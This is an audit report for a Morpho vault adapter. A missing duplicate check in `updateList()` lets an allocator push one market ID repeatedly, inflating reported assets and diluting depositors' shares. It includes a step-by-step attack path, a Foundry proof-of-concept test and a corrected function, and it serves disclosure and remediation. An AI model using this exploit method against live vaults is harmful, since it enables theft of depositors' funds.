# [CRITICAL] Market ID Duplication leads to Share Price Inflation and Fund Theft

## Vulnerable Code
`src/adapters/MorphoMarketV1AdapterV2.sol:242` — `updateList()`

## Root Cause
The `updateList` function in `MorphoMarketV1AdapterV2` is responsible for adding/removing market IDs from the `marketIds` array based on the change in allocation. However, it fails to check if a market ID is already present in the list before adding it when `oldAllocation == 0` and `newAllocation > 0`.

Due to interest accrual in Morpho Blue, the vault's tracked `allocation` (representing the principal) can become zero while the adapter's `expectedSupplyAssets` (principal + interest) remains positive. In this state, calling `allocate` with 0 assets causes `oldAllocation` to be 0 and `newAllocation` to be the remaining interest, triggering a duplicate push of the `marketId` into the `marketIds` array.

## Attack Path
1. **Initial State:** A vault is configured with a `MorphoMarketV1AdapterV2`. Alice (victim) deposits assets, and they are allocated to a Morpho market.
2. **Interest Accrual:** Time passes, and the Morpho market accrues interest.
3. **Deallocation:** The allocator deallocates Alice's principal. The vault's internal `allocation` for this market becomes 0.
4. **Logic Divergence:** Because interest remains, `expectedSupplyAssets` is still > 0. The market was NOT removed from `marketIds` during deallocation because `newAllocation` was > 0.
5. **Duplication Attack:** The attacker (or any allocator) calls `vault.allocate(adapter, marketParams, 0)` multiple times. Each call sees `oldAllocation == 0` and `newAllocation > 0`, causing `updateList` to push the same `marketId` repeatedly.
6. **Inflation:** `realAssets()` sums `expectedSupplyAssets` for every entry in `marketIds`. With many duplicates, the vault's reported `totalAssets` becomes massively inflated.
7. **Theft:** The inflated share price allows existing share holders to redeem for more assets than the vault actually holds, or causes new depositors to receive almost no shares for their assets, effectively losing their funds to the vault.

## PoC
```bash
# To run the PoC, add the following test to test/VulnerabilityPoC.t.sol and run:
FOUNDRY_PROFILE=no_via_ir forge test --match-path test/VulnerabilityPoC.t.sol -vvv
```

```solidity
    function testCriticalSharePriceInflation() public {
        uint256 assets = 1000e18;

        // Alice deposits 1000 tokens into the vault
        deal(address(loanToken), alice, assets);
        vm.startPrank(alice);
        loanToken.approve(address(vault), assets);
        vault.deposit(assets, alice);
        vm.stopPrank();

        // Allocator allocates Alice's funds to the Morpho market
        vm.prank(allocator);
        vault.allocate(address(adapter), abi.encode(marketParams), assets);

        bytes32 mid = adapter.ids(marketParams)[2];
        assertEq(adapter.marketIdsLength(), 1, "Initial marketIdsLength should be 1");

        // 1. Accrue interest in Morpho Blue (simulate time passing)
        uint256 interest = 10e18;
        _overrideMarketTotalSupplyAssets(int256(interest));
        deal(address(loanToken), address(morpho), interest);

        // 2. Alice withdraws her initial principal.
        // This will bring vault allocation for this market to 0,
        // but the market stays in adapter's list because interest remains.
        vm.startPrank(alice);
        vault.withdraw(assets, alice, alice);
        vm.stopPrank();

        // Verify state
        assertEq(vault.allocation(mid), 0, "Vault allocation should be 0");
        uint256 remainingInterest = adapter.expectedSupplyAssets(marketId);
        assertGt(remainingInterest, 0, "Remaining interest should be > 0");
        assertEq(adapter.marketIdsLength(), 1, "Market should still be in the list");

        // 3. ATTACK: Any allocator can now trigger duplication indefinitely.
        for(uint256 i = 0; i < 50; i++) {
            vm.prank(allocator);
            vault.allocate(address(adapter), abi.encode(marketParams), 0);
        }

        // Market ID is now duplicated 51 times!
        uint256 finalLength = adapter.marketIdsLength();
        assertGt(finalLength, 10, "Market ID should be duplicated");

        // 4. Demonstrate impact: Massive totalAssets inflation
        uint256 inflatedTotalAssets = vault.totalAssets();
        assertGt(inflatedTotalAssets, (remainingInterest * 50), "Assets should be massively inflated");

        // 5. Demonstrate impact: Theft of funds / Share price manipulation
        deal(address(loanToken), bob, 1000e18);
        vm.startPrank(bob);
        loanToken.approve(address(vault), 1000e18);
        uint256 bobShares = vault.deposit(1000e18, bob);
        vm.stopPrank();

        assertLt(bobShares, 1000e18 / 2, "Bob received way too few shares");
    }
```

## Impact
This is a **CRITICAL** vulnerability. It allows for permanent inflation of the vault's share price, leading to direct loss of funds for users and potential total drainage of the vault by malicious or compromised allocators. It also enables a Denial of Service attack on all vault interactions.

## Fix
Make `updateList` idempotent by checking if the `marketId` is already present before pushing to the `marketIds` array.

```solidity
    function updateList(bytes32 marketId, uint256 oldAllocation, uint256 newAllocation) internal {
        if (oldAllocation > 0 && newAllocation == 0) {
            for (uint256 i = 0; i < marketIds.length; i++) {
                if (marketIds[i] == marketId) {
                    marketIds[i] = marketIds[marketIds.length - 1];
                    marketIds.pop();
                    break;
                }
            }
        } else if (oldAllocation == 0 && newAllocation > 0) {
            for (uint256 i = 0; i < marketIds.length; i++) {
                if (marketIds[i] == marketId) return;
            }
            marketIds.push(marketId);
        }
    }
```

## Status
CONFIRMED
